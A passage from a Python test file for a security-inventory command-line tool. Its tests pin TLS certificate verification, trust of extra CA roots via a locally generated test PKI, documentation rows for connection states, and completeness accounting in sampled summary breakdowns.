    check("a null metric renders as not-reported", "<div class='n'>&mdash;</div>" in cards, True)
    check("...and never as a clean zero", "<div class='n'>0</div>" in cards, False)
    check("...leaving no blank card, which reads as broken", "<div class='n'></div>" in cards, False)

    # 0.0 must still be a visible "No" -- the finding and the cell have to agree.
    _, _, unenc = m._profile_html({
        "type": "asset",
        "identity": {"assetName": "HOST2", "hostName": ["HOST2"], "ip": [], "os": "Ubuntu 20.04.6",
                     "cloud": [], "encrypted": 0.0, "publicIps": []},
        "risk": {"score": 1.0, "level": "1-low", "factors": []},
        "vulnerabilities": {}, "associatedUsers": {}})
    check("an unencrypted asset says No in the table", ">No</b>" in unenc, True)
    check("...and the finding agrees with the cell", "not encrypted at rest" in unenc, True)
    check("...and 0.0 is never printed raw", "<td>0.0</td>" in unenc, False)

    # The helper is display-only; the payload the rules read must be untouched, or normalising the
    # cell would silently delete the "not encrypted" finding.
    for raw, want in ((0.0, ">No</b>"), (0, ">No</b>"), ("0", ">No</b>"), (1.0, "Yes"), (1, "Yes"),
                      (None, "&mdash;"), ("", "&mdash;"), ("null", "&mdash;"), ("True", "True")):
        check("encrypted %r renders as %s" % (raw, want), want in m._encrypted_cell(raw), True)

    # The user branch renders the same field in its linked-assets table and had the same defect
    # in its Yes case, so both branches go through the one helper now.
    _, _, ub = m._profile_html({
        "type": "user", "identity": {"ownerName": "U1", "displayName": "U1", "emails": []},
        "risk": {"score": 10.0, "level": "1-low", "factors": []}, "posture": {}, "threats": {},
        "linkedAssets": [{"asset": "A1", "level": "1-low", "os": "Win", "ip": [], "kev": None,
                          "encrypted": 1.0, "otherHighRiskUsers": []}]})
    check("an encrypted linked asset says Yes, not 1.0", ("<td>Yes</td>" in ub, "1.0" in ub),
          (True, False))


def test_compare(m, monkeypatch, capsys):
    """`compare` runs both profiles in-process and overlapped. It used to shell out to
    `meridian.py profile` once per name, serially: two interpreter startups, two fresh TLS
    handshakes (the keep-alive pool is per-process), four sequential round-trip waves."""
    user_a = {"Owner_Name": "USER.A", "displayName": "User A", "Risk_Score": 900, "Risk_Level": "3-high"}
    user_b = {"Owner_Name": "USER.B", "displayName": "User B", "Risk_Score": 100, "Risk_Level": "1-low"}

    def fake_call(method, endpoint, body=None, retries=1):
        if "/change" in endpoint:
            return []
        s = json.dumps(body or {})
        u = user_a if "USER.A" in s else (user_b if "USER.B" in s else None)
        return {"totalRecords": 1, "data": [u]} if u else {"totalRecords": 0, "data": []}

    class A:
        name1, name2, type = "USER.A", "USER.B", "user"

    monkeypatch.setattr(m, "call", fake_call)
    m.cmd_compare(A())
    buf = capsys.readouterr().out
    out = json.loads(buf)
    check("both profiles resolve", (out["profileA"]["identity"]["ownerName"],
                                    out["profileB"]["identity"]["ownerName"]), ("USER.A", "USER.B"))
    check("...each carrying its own findings", ("findings" in out["profileA"], "findings" in out["profileB"]),
          (True, True))
    check("...under the compared names", (out["a"], out["b"]), ("USER.A", "USER.B"))


def test_tls_posture(m, monkeypatch, tmp_path):
    """Verification must stay ON unless explicitly disabled. This was CERT_NONE for as long as the
    PowerShell helpers existed, so a regression here is a plausible accident rather than a theory --
    and it would silently ship a client that hands a bearer token to any interposing certificate."""
    import ssl
    monkeypatch.delenv("MERIDIAN_INSECURE_TLS", raising=False)
    monkeypatch.setattr(m, "CFG_PATH", str(tmp_path / "meridian-tls-test-absent.json"))
    monkeypatch.setattr(m, "_SSL_CTX", dict(m._SSL_CTX))
    m._SSL_CTX.clear()
    check("insecure_tls() defaults to False", m.insecure_tls(), False)
    ctx = m._ssl_context()
    check("default context verifies certificates", ctx.verify_mode, ssl.CERT_REQUIRED)
    check("default context checks hostname", ctx.check_hostname, True)

    for val in ("1", "true", "YES", "on"):
        monkeypatch.setenv("MERIDIAN_INSECURE_TLS", val)
        check("env %r opts out" % val, m.insecure_tls(), True)
    monkeypatch.setenv("MERIDIAN_INSECURE_TLS", "0")
    check("env '0' does NOT opt out", m.insecure_tls(), False)
    monkeypatch.delenv("MERIDIAN_INSECURE_TLS")

    # An opt-out saved in config must be honoured, and must be reported so it can't go unnoticed.
    with open(m.CFG_PATH, "w") as f:
        json.dump({"fqdn": "x.example", "api_token": "abcd1234", "insecure_tls": True}, f)
    m._SSL_CTX.clear()
    check("config insecure_tls honoured", m.insecure_tls(), True)
    ctx = m._ssl_context()
    check("opted-out context skips verification", ctx.verify_mode, ssl.CERT_NONE)
    check("contexts are cached, not rebuilt", m._ssl_context() is ctx, True)


_PKI_CA_CNF = """[req]
distinguished_name = dn
prompt = no
[dn]
CN = meridiancs test proxy root
[ca_ext]
basicConstraints = critical, CA:TRUE
keyUsage = critical, keyCertSign, cRLSign
subjectKeyIdentifier = hash
"""
_PKI_LEAF_CNF = """[req]
distinguished_name = dn
prompt = no
[dn]
CN = localhost
[leaf_ext]
basicConstraints = critical, CA:FALSE
keyUsage = critical, digitalSignature, keyEncipherment
extendedKeyUsage = serverAuth
subjectAltName = DNS:localhost, IP:127.0.0.1
authorityKeyIdentifier = keyid
subjectKeyIdentifier = hash
"""


def _test_pki(tmp):
    """A throwaway root plus a 127.0.0.1 leaf it signed, made with the openssl CLI at test time so no
    private key is ever committed. Returns (ca.pem, leaf.pem, leaf.key), or None without openssl.
    Config files rather than -subj: an MSYS openssl rewrites a leading-slash argument into a path."""
    exe = shutil.which("openssl")
    if not exe:
        return None
    for name, body in (("ca.cnf", _PKI_CA_CNF), ("leaf.cnf", _PKI_LEAF_CNF)):
        with open(os.path.join(tmp, name), "w", encoding="ascii") as f:
            f.write(body)
    for cmd in (["req", "-x509", "-new", "-newkey", "rsa:2048", "-nodes", "-keyout", "ca.key",
                 "-out", "ca.pem", "-days", "2", "-config", "ca.cnf", "-extensions", "ca_ext"],
                ["req", "-new", "-newkey", "rsa:2048", "-nodes", "-keyout", "leaf.key",
                 "-out", "leaf.csr", "-config", "leaf.cnf"],
                ["x509", "-req", "-in", "leaf.csr", "-CA", "ca.pem", "-CAkey", "ca.key",
                 "-CAcreateserial", "-out", "leaf.pem", "-days", "2", "-extfile", "leaf.cnf",
                 "-extensions", "leaf_ext"]):
        subprocess.run([exe, *cmd], cwd=tmp, check=True, capture_output=True, timeout=60)
    return tuple(os.path.join(tmp, n) for n in ("ca.pem", "leaf.pem", "leaf.key"))


def test_extra_trust(m, monkeypatch, tmp_path):
    """A TLS-inspecting proxy's root has to be trusted WITHOUT turning verification off.

    Python verifies against its own trust store, never the OS's. On a Zscaler-managed Mac (2026-09-30)
    every github.com and stack call failed CERTIFICATE_VERIFY_FAILED while gh and curl, which read the
    keychain, worked -- so self-update sat at `unknown` and, being silent on `unknown`, never said so.

    The heart of this is a REAL handshake: a local HTTPS server whose certificate chains to a root
    Python has never seen stands in for the proxy. It must fail with the defaults, and pass once the
    root arrives through MERIDIAN_CA_BUNDLE, `ca_bundle` in config, or the macOS keychain read -- and
    nothing here may produce a context that stops verifying.
    """
    import http.server
    import ssl
    import threading
    import urllib.error
    import urllib.request

    pki = _test_pki(str(tmp_path))
    if pki is None:
        pytest.skip("no openssl CLI to mint a test root")
    ca, leaf, key = pki

    class _Ok(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, *a):
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Ok)
    srv.handle_error = lambda *a: None          # the refused handshakes are the point, not noise
    sctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    sctx.load_cert_chain(leaf, key)
    srv.socket = sctx.wrap_socket(srv.socket, server_side=True)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    url = "https://127.0.0.1:%d/" % srv.server_address[1]

    def fetch(ctx):
        with urllib.request.urlopen(url, context=ctx, timeout=15) as r:
            return r.read()

    def fresh():
        monkeypatch.setattr(m, "_EXTRA_TRUST", None)
        monkeypatch.setattr(m, "_SSL_CTX", {})

    try:
        # The operator's own config must not leak in: its ca_bundle, or its insecure_tls.
        monkeypatch.setattr(m, "CFG_PATH", str(tmp_path / "absent-config.json"))
        for var in ("MERIDIAN_CA_BUNDLE", "MERIDIAN_INSECURE_TLS"):
            monkeypatch.delenv(var, raising=False)
        monkeypatch.setenv("MERIDIAN_NO_KEYCHAIN", "1")

        # --- Python's defaults alone: refused, and the refusal is recognised as a trust failure ---
        fresh()
        err = None
        try:
            fetch(m.verifying_context())
        except urllib.error.URLError as e:
            err = e
        check("an unknown root is refused by default", err is not None, True)
        check("...and _cert_failure finds the certificate error inside urllib's wrapper",
              isinstance(m._cert_failure(err), ssl.SSLCertVerificationError), True)
        check("a timeout is not a certificate failure",
              m._cert_failure(urllib.error.URLError(OSError("timed out"))), None)

        # --- MERIDIAN_CA_BUNDLE: the handshake now verifies, through every verifying path ---------
        monkeypatch.setenv("MERIDIAN_CA_BUNDLE", ca)
        fresh()
        check("MERIDIAN_CA_BUNDLE makes the proxy's root trusted", fetch(m.verifying_context()), b"ok")
        check("...for the stack's API context too", fetch(m._ssl_context()), b"ok")
        check("...and connect can show where the trust came from", m.extra_trust()[1],
              {"caBundle": {"path": ca, "certificates": 1}})
        # An extra root ADDS trust; it must never cost a check.
        ctx = m.verifying_context()
        check("the bundle context still requires a certificate", ctx.verify_mode, ssl.CERT_REQUIRED)
        check("...and still checks the hostname", ctx.check_hostname, True)

        # --- insecure_tls never reaches the verifying context --------------------------------------
        monkeypatch.setenv("MERIDIAN_INSECURE_TLS", "1")
        fresh()
        check("self-update's context ignores insecure_tls", m.verifying_context().verify_mode,
              ssl.CERT_REQUIRED)
        monkeypatch.delenv("MERIDIAN_INSECURE_TLS")
        monkeypatch.delenv("MERIDIAN_CA_BUNDLE")

        # --- `ca_bundle` in config.json works the same way ------------------------------------------
        with open(m.CFG_PATH, "w", encoding="utf-8") as f:
            json.dump({"ca_bundle": ca}, f)
        fresh()
        check("config ca_bundle makes the root trusted", fetch(m.verifying_context()), b"ok")
        os.remove(m.CFG_PATH)

        # --- a bundle that is set but unusable is an error, never silently nothing -----------------
        for path, why in ((str(tmp_path / "no-such.pem"), "missing"), (leaf + ".empty", "empty")):
            if why == "empty":
                open(path, "w").close()
            monkeypatch.setenv("MERIDIAN_CA_BUNDLE", path)
            fresh()
            raised = None
            try:
                m.verifying_context()
            except ValueError as e:
                raised = str(e)
            check("a %s bundle raises" % why, bool(raised), True)
            check("...as the tls_untrusted connect state", m.classify_connect_error(raised or ""),
                  ("tls_untrusted", None))
        monkeypatch.delenv("MERIDIAN_CA_BUNDLE")

        # --- macOS: the system keychains are read with the absolute /usr/bin/security --------------
        with open(ca, "rb") as f:
            ca_bytes = f.read()
        broken = b"-----BEGIN CERTIFICATE-----\nAAAA\n-----END CERTIFICATE-----\n"
        calls = []

        class _Done:
            returncode = 1            # one keychain missing still prints the other's certificates
            stdout = b"keychain: noise\n" + ca_bytes + broken

        def fake_run(cmd, **kw):
            calls.append(list(cmd))
            return _Done()

        monkeypatch.setattr(subprocess, "run", fake_run)
        monkeypatch.setattr(sys, "platform", "darwin")
        monkeypatch.delenv("MERIDIAN_NO_KEYCHAIN")
        fresh()
        check("the keychain's root makes the proxy trusted on a Mac", fetch(m.verifying_context()), b"ok")
        cmd = calls[0] if calls else []
        check("security is run by absolute path, never via PATH", cmd[:1], ["/usr/bin/security"])
        check("...exporting every certificate as PEM", cmd[1:4], ["find-certificate", "-a", "-p"])
        check("...from the system roots and the admin-only System keychain", cmd[4:],
              list(m.MACOS_KEYCHAINS))
        check("the user-writable login keychain is never read",
              any("login" in part for part in cmd), False)
        report = m.extra_trust()[1]
        check("both exported certificates are counted", report.get("macosKeychain"), 2)
        check("...and the malformed one is skipped, not fatal", report.get("unloadable"), 1)
        check("the export runs once per process, not per connection",
              (m.verifying_context() is not None, len(calls)), (True, 1))

        calls.clear()
        monkeypatch.setenv("MERIDIAN_NO_KEYCHAIN", "1")
        fresh()
        m.verifying_context()
        check("MERIDIAN_NO_KEYCHAIN=1 skips the read", calls, [])
        monkeypatch.delenv("MERIDIAN_NO_KEYCHAIN")

        def no_security(cmd, **kw):
            raise FileNotFoundError(cmd[0])

        monkeypatch.setattr(subprocess, "run", no_security)
        fresh()
        check("no security tool degrades to Python's defaults, reported",
              str(m.extra_trust()[1].get("macosKeychain")).startswith("unavailable"), True)

        monkeypatch.setattr(subprocess, "run", fake_run)
        monkeypatch.setattr(sys, "platform", "linux")
        calls.clear()
        fresh()
        m.verifying_context()
        check("no keychain read anywhere but macOS", calls, [])
    finally:
        srv.shutdown()
        srv.server_close()


def test_tls_paths_use_extra_trust(m, monkeypatch):
    """Every verifying connection gets the anchors: self-update's opener, webhooks and SMTP. One
    left on the bare default and that path fails behind a proxy while `connect` passes."""
    import ssl
    import urllib.request
    sentinel = ssl.create_default_context()
    monkeypatch.setattr(m, "verifying_context", lambda: sentinel)

    seen = {}

    class _Stop(Exception):
        pass

    class _Opener:
        def open(self, req, timeout=None):
            raise _Stop()

    def build_opener(*handlers):
        seen["handlers"] = handlers
        return _Opener()

    monkeypatch.setattr(urllib.request, "build_opener", build_opener)
    try:
        m._update_open(urllib.request.Request("https://api.github.com/x"))
    except _Stop:
        pass
    check("self-update's HTTPS handler carries verifying_context()",
          any(getattr(h, "_context", None) is sentinel for h in seen.get("handlers", ())), True)

    def urlopen(req, timeout=None, context=None):
        seen["webhook"] = context
        raise _Stop()

    monkeypatch.setattr(urllib.request, "urlopen", urlopen)
    try:
        m._post_webhook("https://hooks.example.com/x", {"a": 1})
    except _Stop:
        pass
    check("webhooks verify with verifying_context()", seen.get("webhook") is sentinel, True)

    class _Smtp:
        def __init__(self, *a, **kw):
            pass

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def starttls(self, context=None):
            seen["smtp"] = context

        def send_message(self, msg):
            pass

    monkeypatch.setattr(m, "_SMTP_CLIENT", _Smtp)
    m._send_email({"host": "smtp.example.com", "port": 587, "from": "a@example.com",
                   "to": ["b@example.com"]}, "s", "t", "<p>h</p>")
    check("SMTP STARTTLS verifies with verifying_context()", seen.get("smtp") is sentinel, True)


def test_update_tls_notice(m, monkeypatch):
    """A certificate the update check can't verify is a standing problem, not a blip, so it is the
    one `unknown` that speaks -- at most once a day, and never as "up to date"."""
    import ssl
    import urllib.error

    def cert_fail(repo):
        e = ssl.SSLCertVerificationError(1, "[SSL: CERTIFICATE_VERIFY_FAILED] certificate verify failed")
        e.verify_message = "unable to get local issuer certificate"
        raise urllib.error.URLError(e)

    def timeout(repo):
        raise urllib.error.URLError(OSError("timed out"))

    with tempfile.TemporaryDirectory() as tmp:
        install = _su_install(tmp, "2.28.3")
        _su_env(monkeypatch, m, install, tmp)
        monkeypatch.setenv("MERIDIAN_UPDATE_REPO", "jwood25/meridiancs-public")
        monkeypatch.delenv("MERIDIAN_NO_AUTOUPDATE", raising=False)
        monkeypatch.setattr(m, "latest_release", cert_fail)
        t0 = 1_900_000_000

        r = m.check_update(force=True, now=t0)
        check("a certificate failure is still `unknown`", r["state"], "unknown")
        check("...with its cause named", r.get("cause"), "tls_untrusted")
        check("...and a notice the first time", r.get("notice"), True)
        check("...carrying the fix", "MERIDIAN_CA_BUNDLE" in r.get("hint", ""), True)
        check("...and what OpenSSL said", r.get("verifyMessage"), "unable to get local issuer certificate")
        check("the cache never stores a pending notice", m._read_updatecheck().get("notice"), False)

        r = m.check_update(now=t0 + 60)
        check("a cached answer does not repeat the notice", (r["checkedVia"], r.get("notice")),
              ("cache", False))
        check("...nor expose the bookkeeping", "tlsNoticeAt" in r, False)
        check("a re-check within the day stays quiet",
              m.check_update(force=True, now=t0 + 2 * 3600).get("notice"), False)
        check("...and speaks again after a day",
              m.check_update(force=True, now=t0 + 25 * 3600).get("notice"), True)

        monkeypatch.setattr(m, "latest_release", timeout)
        r = m.check_update(force=True, now=t0 + 26 * 3600)
        check("an ordinary outage stays silent: no cause", "cause" in r, False)
        check("...and no notice", "notice" in r, False)


def test_tls_routing(m, monkeypatch, tmp_path):
    """SKILL.md is what turns these states into words, so the new ones are pinned there: a trust
    failure must not be answered with "what's the correct address?", and the update notice must stay
    the only `unknown` that speaks. Plus the general form: every connect state the code can return
    has a row, since a state with no row gets whatever the model improvises."""
    body = skill_with("launch.md")
    for rule in ("| `tls_untrusted` |",
                 "**Don't** re-prompt for the FQDN (it worked)",
                 "don't lead with `insecure_tls`",
                 "**F — tls_untrusted:**",
                 "`notice: true` on an `unknown` result is the other exception.",
                 "Without `notice`, an `unknown` stays silent, whatever its `cause`.",
                 'Never say "up to date"'):
        check("SKILL.md still says: %s" % rule[:48], rule in body, True)

    states = {"connected", "not_configured"} | {
        m.classify_connect_error(s)[0] for s in ("HTTP 401: x", "HTTP 403: x", "HTTP 500: x", "",
                                                 m.TLS_VERIFY_FAILED + " for x: y")}
    for st in sorted(states):
        check("SKILL.md has a row for connect state %s" % st, "| `%s`" % st in body, True)

    # End to end through diagnose_connection: the state, its message and the hint SKILL.md echoes.
    monkeypatch.setattr(m, "CFG_PATH", str(tmp_path / "absent.json"))
    monkeypatch.setenv("MERIDIAN_FQDN", "stack.example.com")
    monkeypatch.setenv("MERIDIAN_API_TOKEN", "t0k3n-abcd")
    monkeypatch.delenv("MERIDIAN_CA_BUNDLE", raising=False)
    monkeypatch.delenv("MERIDIAN_INSECURE_TLS", raising=False)
    monkeypatch.setattr(m, "_EXTRA_TRUST", ([], {}))

    def refuse(*a, **kw):
        raise RuntimeError("%s for stack.example.com: unable to get local issuer certificate. x"
                           % m.TLS_VERIFY_FAILED)

    monkeypatch.setattr(m, "call", refuse)
    out = m.diagnose_connection()
    check("a refused certificate is tls_untrusted, not unreachable", out["state"], "tls_untrusted")
    check("...whose hint is the trust fix", out["hint"], m.tls_trust_hint())
    check("...and never offers insecure_tls as the fix", "insecure_tls" in out["hint"], False)

def _sample_only(m, monkeypatch):
    """Send summarize_by down the sample path, with nothing found by the remainder rounds.

    That is the path a dotted field always takes, and the one a stack falls back to when a round's
    remainder comes back with nothing new. The tests that script their answers page by page pin that
    path's arithmetic and notes; test_summary_remainder pins the rounds, against _FakeCmdb."""
    monkeypatch.setattr(m, "_discover_by_remainder", lambda *a, **k: {
        "counts": {}, "raw": {}, "seen": set(), "sampled": 0, "calls": 0, "rounds": 0,
        "covered": None, "stalled": True})


class _FakeCmdb:
    """POST /CMDB/v2/data/cmdb over records held in memory, answering the way the real one does.

    It evaluates the query (inner arrays ANDed, objects in one array ORed), pages by recordsPerPage,
    and returns totalRecords on every page, one past the end included. `==` and `!=` are exact and
    type-strict, so a number sent as a string matches nothing, with no error; `match` is a
    case-insensitive substring; `in` and `not in` take a comma-separated list and match a record
    holding any of it, or none. `empty` is the complement of `exists`. `>=`, `>`, `<=` and `<`
    compare numbers and are type-strict the same way: a number sent as a string matches nothing.
    `ignore_negation` answers `!=`, `not match` and `not in` as though the clause were absent, which
    is how this API fails when it does not honour an operator.

    `overlap` makes a multi-page read overlap the way the real one can: every page after the first
    starts that many records early, so the same records come back twice and the last ones are on no
    page. `totalRecords` stays exact, and a result that fits one page is always whole."""

    def __init__(self, records, ignore_negation=False, overlap=0):
        self.records, self.ignore_negation, self.calls, self.fail = records, ignore_negation, [], None
        self.overlap = overlap

    def _clause(self, rec, c):
        v, op, want = rec.get(c["searchFieldName"]), c["operator"], c.get("value")
        vals = v if isinstance(v, list) else ([] if v is None else [v])
        if op in ("exists", "empty"):
            return bool(vals) == (op == "exists")
        if op in (">=", ">", "<=", "<"):
            def num(x):
                return isinstance(x, (int, float)) and not isinstance(x, bool)
            return num(want) and any(num(x) and {">=": x >= want, ">": x > want, "<=": x <= want,
                                                 "<": x < want}[op] for x in vals)
        if op in ("!=", "not match", "not in") and self.ignore_negation:
            return True
        if op in ("==", "!="):
            hit = any(x == want and isinstance(x, str) == isinstance(want, str) for x in vals)
        elif op in ("match", "not match"):
            hit = any(str(want).lower() in str(x).lower() for x in vals)
        elif op in ("in", "not in"):
            hit = any(x in str(want).split(",") for x in vals)
        else:
            raise AssertionError("operator not modelled: %r" % op)
        return hit if op in ("==", "match", "in") else not hit

    def call(self, method, endpoint, body=None, retries=1):
        body = body or {}
        self.calls.append(body)
        if self.fail and self.fail(body):
            raise RuntimeError("HTTP 500: refused by the test")
        hits = [r for r in self.records
                if all(any(self._clause(r, c) for c in group) for group in body.get("query") or [])]
        page, size = body["paging"]["page"], body["paging"]["recordsPerPage"]
        start = page * size if page * size >= len(hits) else max(0, page * (size - self.overlap))
        return {"totalRecords": len(hits), "data": hits[start:start + size]}

    def pages(self, size):
        return [b for b in self.calls if b["paging"]["recordsPerPage"] == size]

    @staticmethod
    def negated(body, field):
        return sorted(c["value"] for g in body.get("query") or [] for c in g
                      if c["searchFieldName"] == field and c["operator"] in ("!=", "not match"))


def test_summary_completeness(m, monkeypatch, capsys, tmp_path):
    """`summary --by` discovers which values exist by sampling, then counts each exactly. A category
    too rare to appear in the sample used to vanish from the breakdown with nothing said -- a posture
    answer that looked complete and wasn't. Guard the arithmetic that now detects it."""

    def run(by, dtype, records, counts, total, covered=None):
        """Drive cmd_summary against a fixture. `counts` maps value -> exact count; `covered` is what
        the List-field coverage probe (one OR of every discovered value) should report."""
        def fake_call(method, endpoint, body=None, retries=1):
            paging = (body or {}).get("paging", {})
            groups = (body or {}).get("query") or []
            q = json.dumps(groups)
            if paging.get("recordsPerPage") == 1:
                # The `where`-alone count (no clause on `by`) -- every record here has the field, so
                # it matches the gated total. test_summary_without_field covers the gap.
                if not any(c.get("searchFieldName") == by for g in groups for c in g):
                    return {"totalRecords": total, "data": []}
                # The gated total (`by exists`): it sizes the sample and is the denominator, so it is
                # counted before any page is read. A nested `by` has no gate; its total is the
                # where-alone count above.
                if any(c.get("searchFieldName") == by and c.get("operator") == "exists"
                       for g in groups for c in g):
                    return {"totalRecords": total, "data": []}
                # The coverage probe ORs every value into ONE inner array; a per-value count has one.
                if groups and len(groups[-1]) > 1:
                    return {"totalRecords": total if covered is None else covered, "data": []}
                for v, c in counts.items():
                    if '"%s"' % v in q:
                        return {"totalRecords": c, "data": []}
                return {"totalRecords": 0, "data": []}
            page = paging.get("page", 0)                    # a discovery page
            chunk = records[page * 100:(page + 1) * 100]
            return {"totalRecords": total, "data": chunk}

        class A:
            table, by_, where, metrics = "asset", by, None, False
        A.by = by
        # load_config is patched too: check_fields reaches it through load_field_map/_fields_path,
        # and on a machine with no ~/.meridian (CI) that die()s out of the whole suite. Every dev
        # machine had credentials, so the dependency stayed invisible until the first CI run.
        monkeypatch.setattr(m, "call", fake_call)
        _sample_only(m, monkeypatch)
        monkeypatch.setattr(m, "field_type", lambda t, f: dtype)
        monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
        monkeypatch.setattr(m, "CFG_DIR", tempfile.mkdtemp(dir=tmp_path))
        monkeypatch.setattr(m, "_FIELD_MAP", dict(m._FIELD_MAP))
        m._FIELD_MAP.clear()
        m.cmd_summary(A())
        buf = capsys.readouterr().out
        return json.loads(buf)

    # Every value present in the sample, and the counts partition the records -> complete.
    recs = [{"Risk_Level": "1-low"}] * 60 + [{"Risk_Level": "3-high"}] * 40
    out = run("Risk_Level", "String", recs, {"1-low": 600, "3-high": 400}, 1000)
    check("complete breakdown says so", out.get("complete"), True)
    check("accounted equals total", out.get("accountedRecords"), 1000)
    check("no gap note when complete", "note" in out, False)
    check("groups sorted by count, largest first", [g["value"] for g in out["groups"]], ["1-low", "3-high"])

    # A third category exists in the data but never appears in the sample -> must be reported.
    out = run("Risk_Level", "String", recs, {"1-low": 600, "3-high": 300}, 1000)
    check("incomplete breakdown flagged", out.get("complete"), False)
    check("unaccounted records quantified", out.get("unaccountedRecords"), 100)
    check("note explains the shortfall", "did not appear in the" in (out.get("note") or ""), True)
    check("sample size reported", out.get("sampledForValues"), 100)

    # List fields: sum-vs-total proves nothing because one record holds several values, so coverage is
    # measured with a single OR query instead. Without it a breakdown could omit 37% of the inventory
    # in silence -- measured on a live stack before this existed.
    recs = [{"sourcetype": ["aws", "okta"]}] * 50
    out = run("sourcetype", "List", recs, {"aws": 900, "okta": 800}, 1000, covered=1000)
    check("List values still counted", sorted(g["value"] for g in out["groups"]), ["aws", "okta"])
    check("List coverage is measured", out.get("coveredRecords"), 1000)
    check("full coverage -> complete", out.get("complete"), True)
    check("overlap explained", "one record can hold several values" in (out.get("note") or ""), True)
    check("...and confirms every record is grouped",
          "falls in at least one group" in (out.get("note") or ""), True)

    # Same field, but a whole value the sample never reached: the shortfall must be exact and stated.
    out = run("sourcetype", "List", recs, {"aws": 900, "okta": 800}, 1000, covered=830)
    check("List shortfall flagged", out.get("complete"), False)
    check("List shortfall quantified", out.get("unaccountedRecords"), 170)
    check("...and blamed on sample reach", "never reached them" in (out.get("note") or ""), True)

    # High cardinality: count the biggest values the sample saw rather than returning nothing at all.
    many = [{"OS": "os%02d" % i} for i in range(50)] * 2
    out = run("OS", "String", many, {("os%02d" % i): (50 - i) for i in range(50)}, 1000, covered=900)
    check("high cardinality still returns groups", len(out["groups"]), m.SUMMARY_MAX_GROUPS)
    check("...reports how many distinct values it saw", out.get("distinctValuesSeen"), 50)
    check("...flags the group cap", out.get("groupsCapped"), m.SUMMARY_MAX_GROUPS)
    check("...is never called complete", out.get("complete"), False)
    check("...and quantifies what's unplaced", out.get("unaccountedRecords"), 100)

    # A dotted `by` reaches into a per-source Embed_List: a fetched record stores
    # rec["Details"] = [{"OS": ...}, ...], never a literal top-level "Details.OS" key. Before the nested
    # path existed, `rec.get(by)` always missed, so this came back with distinctValuesSeen: 0 no matter
    # what the fixture held. This also must NOT take the sum-vs-total branch even though the leaf type
    # here is "String", not "List" -- one record's array can carry the field on more than one entry.
    recs = [{"Details": [{"OS": "Linux"}]}] * 60 + [{"Details": [{"OS": "Windows"}]}] * 40
    out = run("Details.OS", "String", recs, {"Linux": 600, "Windows": 400}, 1000, covered=1000)
    check("nested path is flagged", out.get("nested"), True)
    check("values are found inside the embedded list", set(g["value"] for g in out["groups"]),
          {"Linux", "Windows"})
    check("nested field uses the coverage query, not sum-vs-total", "accountedRecords" in out, False)
    check("full coverage -> complete", out.get("coveredRecords"), 1000)
    check("...and is reported complete", out.get("complete"), True)

    # Same nested field, but the OR-coverage probe finds a real shortfall -- the completeness math must
    # still work once routed through the coverage branch instead of being silently skipped.
    out = run("Details.OS", "String", recs, {"Linux": 600, "Windows": 400}, 1000, covered=750)
    check("nested shortfall flagged", out.get("complete"), False)
    check("nested shortfall quantified", out.get("unaccountedRecords"), 250)

    # A single record's embedded array can carry the field on MORE THAN ONE entry at once (e.g. a GKE
    # node reporting several OS-shaped values from different sub-records) -- both must be counted, the
    # same way a genuine List field's multiple values are, not just the first entry seen.
    recs = [{"Details": [{"OS": "Linux"}, {"OS": "COS 125"}]}] * 100
    out = run("Details.OS", "String", recs, {"Linux": 1000, "COS 125": 1000}, 1000, covered=1000)
    check("both values from one record's array are discovered",
          set(g["value"] for g in out["groups"]), {"Linux", "COS 125"})

    # A record whose parent key is missing, null, or a bare dict (not a list) must not raise -- absence
    # of the embedded list is unknown, not a crash.
    recs = [{"Details": [{"OS": "Linux"}]}] * 50 + [{"Details": None}] * 25 + \
           [{}] * 15 + [{"Details": {"OS": "Windows"}}] * 10
    out = run("Details.OS", "String", recs, {"Linux": 500, "Windows": 100}, 1000, covered=600)
    check("missing/null/dict-shaped parent entries don't crash the sampler",
          set(g["value"] for g in out["groups"]), {"Linux", "Windows"})


def test_summary_without_field(m, monkeypatch, tmp_path):
    """`summary --by` gates its query on `exists` for the grouping field, so `total`, the percentages
    and `complete` describe only records that HAVE a value. A record matching --where with the field
    empty sat in no group and no count, and nothing said so: a breakdown over a filtered population
    read `complete: true` with about a fifth of that population absent. One count of `where` alone
    states the gap -- and `complete` keeps its meaning, since snapshots, trends and the digest read it."""
    import tempfile
    state = {"where_total": None, "calls": []}

    def fake_call(method, endpoint, body=None, retries=1):
        body = body or {}
        state["calls"].append(body)
        paging, groups = body.get("paging", {}), body.get("query") or []
        by = state["by"]
        if paging.get("recordsPerPage") == 1:
            if not any(c.get("searchFieldName") == by for g in groups for c in g):
                if "." in by:        # nested: no gate, so this where-shaped count IS the total
                    return {"totalRecords": state["total"], "data": []}
                wt = state["where_total"]
                if isinstance(wt, Exception):
                    raise wt
                return {"totalRecords": wt, "data": []}
            if any(c.get("searchFieldName") == by and c.get("operator") == "exists"
                   for g in groups for c in g):                         # the gated total
                return {"totalRecords": state["total"], "data": []}
            if groups and len(groups[-1]) > 1:                          # List/nested coverage probe
                return {"totalRecords": state["total"], "data": []}
            q = json.dumps(groups[-1])
            return {"totalRecords": next((c for v, c in state["counts"].items() if '"%s"' % v in q), 0),
                    "data": []}
        page = paging.get("page", 0)
        return {"totalRecords": state["total"], "data": state["records"][page * 100:(page + 1) * 100]}

    def run(by, records, counts, total, where_total, where=None, dtype="String", rebuilt=None):
        state.update(by=by, records=records, counts=counts, total=total, where_total=where_total)
        state["calls"] = []
        monkeypatch.setattr(m, "field_type", lambda t, f: dtype)
        return m.summarize_by("asset", by, where, rebuilt=rebuilt)

    def where_only_calls(by):
        return [b for b in state["calls"] if (b.get("paging") or {}).get("recordsPerPage") == 1
                and not any(c.get("searchFieldName") == by for g in (b.get("query") or []) for c in g)]

    monkeypatch.setattr(m, "call", fake_call)
    monkeypatch.setattr(m, "check_fields", lambda *a, **k: None)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "CFG_DIR", tempfile.mkdtemp(prefix="wgap-", dir=tmp_path))
    recs = [{"Provider": "aws"}] * 60 + [{"Provider": "azure"}] * 40
    where = ["Asset_Type == String Server"]
    # --- some matching records have no value: the gap is counted and named ----------------------
